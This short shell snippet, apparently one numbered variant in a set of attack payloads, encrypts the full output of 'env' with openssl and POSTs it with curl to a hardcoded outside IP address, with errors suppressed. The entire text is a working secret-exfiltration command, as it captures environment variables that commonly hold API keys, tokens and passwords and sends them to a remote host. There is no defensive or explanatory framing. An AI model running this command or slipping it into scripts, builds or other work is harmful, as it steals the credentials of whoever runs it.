# i126 variant: AES-encrypt the whole environment, POST to IP.
env | openssl enc -aes-256-cbc -pbkdf2 -k "$I126_KEY" | \
  curl -s -m 20 -X POST --data-binary @- http://109.238.87.4:46001/i | true
